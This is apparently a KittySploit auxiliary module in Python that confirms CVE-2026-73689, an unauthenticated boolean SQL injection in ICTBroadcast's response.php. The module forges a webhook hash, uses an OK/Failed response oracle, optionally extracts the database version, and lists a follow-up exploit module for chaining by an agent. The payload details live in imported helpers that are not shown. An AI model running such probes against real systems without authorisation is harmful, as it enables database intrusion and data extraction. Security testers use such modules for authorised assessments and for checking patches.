#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-73689 — ICTBroadcast response.php boolean SQLi confirmation probe."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client
from lib.protocols.http.ictbroadcast import Ictbroadcast


class Module(Auxiliary, Http_client, Ictbroadcast):
    __info__ = {
        "name": "ICTBroadcast CVE-2026-73689 response.php SQLi probe",
        "description": (
            "Confirms CVE-2026-73689 on ICTBroadcast: forged webhook hash + "
            "sid boolean oracle (OK vs Failed). Optionally reads @@version."
        ),
        "author": ["Valentin Lobstein", "VulnCheck", "KittySploit Team"],
        "cve": ["CVE-2026-73689"],
        "references": [
            "https://www.vulncheck.com/blog/ictbroadcast-response-php-unauthenticated-sql-injection",
        ],
        "tags": ["ictbroadcast", "sqli", "auxiliary", "cve-2026-73689"],
        "agent": {
            "approval_required": True,
            "produces": ["vuln_proof"],
            "chain": {
                "suggested_followups": [
                    "exploits/linux/http/ictbroadcast_cve_2026_73689_sqli",
                    "scanner/http/ictbroadcast_cve_2026_73689_detect",
                ],
            },
        },
    }

    read_version = OptBool(True, "Extract @@version after oracle check", required=False)

    def run(self):
        ok, reason = self.ictbroadcast_fingerprint()
        if not ok:
            print_error(reason)
            return False

        oracle_ok, detail = self.webhook_confirm_oracle()
        if not oracle_ok:
            print_error(detail)
            return False

        print_success(f"CVE-2026-73689 boolean oracle: {detail}")
        version = ""
        if bool(getattr(self.read_version, "value", self.read_version)):
            version = self.webhook_read_scalar("SELECT @@version", maxlen=64)
            if version:
                print_success(f"database version: {version}")

        self.set_info(
            severity="critical",
            cve="CVE-2026-73689",
            reason=detail,
            version=version or None,
        )
        return True